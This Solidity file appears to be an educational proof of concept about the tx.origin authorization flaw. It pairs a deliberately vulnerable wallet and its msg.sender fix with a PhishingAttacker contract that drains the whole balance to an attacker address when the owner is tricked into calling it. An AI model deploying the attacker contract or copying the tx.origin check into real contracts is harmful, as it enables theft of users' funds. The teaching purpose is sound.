// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @notice Minimal shared interface so one phishing contract targets both wallets.
interface IWallet {
    function transfer(address payable to, uint256 amount) external;
}

/// @title VulnerableTxOriginWallet
/// @notice INTENTIONALLY VULNERABLE — for education / PoC only. Do not deploy.
/// @dev Bug: authorization uses `tx.origin` (the EOA that started the whole
///      transaction) instead of `msg.sender`. If the owner is tricked into
///      calling an attacker contract, that contract can call `transfer` and
///      the check still passes because `tx.origin` is the owner.
contract VulnerableTxOriginWallet is IWallet {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    receive() external payable {}

    function transfer(address payable to, uint256 amount) external {
        // BUG: tx.origin is not authentication for the immediate caller.
        require(tx.origin == owner, "not owner");
        (bool ok,) = to.call{value: amount}("");
        require(ok, "transfer failed");
    }
}

/// @title SafeWallet
/// @notice Fixed version: authorization uses `msg.sender`.
contract SafeWallet is IWallet {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    receive() external payable {}

    function transfer(address payable to, uint256 amount) external {
        require(msg.sender == owner, "not owner");
        (bool ok,) = to.call{value: amount}("");
        require(ok, "transfer failed");
    }
}

/// @title PhishingAttacker
/// @notice Pretends to do something harmless; when the wallet owner calls
///         `trick()`, it forwards a `transfer` call to the wallet. Against
///         the tx.origin wallet this succeeds even though the immediate
///         caller (`msg.sender`) is this contract, not the owner.
contract PhishingAttacker {
    IWallet public immutable wallet;
    address payable public immutable loot;

    constructor(IWallet _wallet, address payable _loot) {
        wallet = _wallet;
        loot = _loot;
    }

    function trick() external {
        wallet.transfer(loot, address(wallet).balance);
    }
}
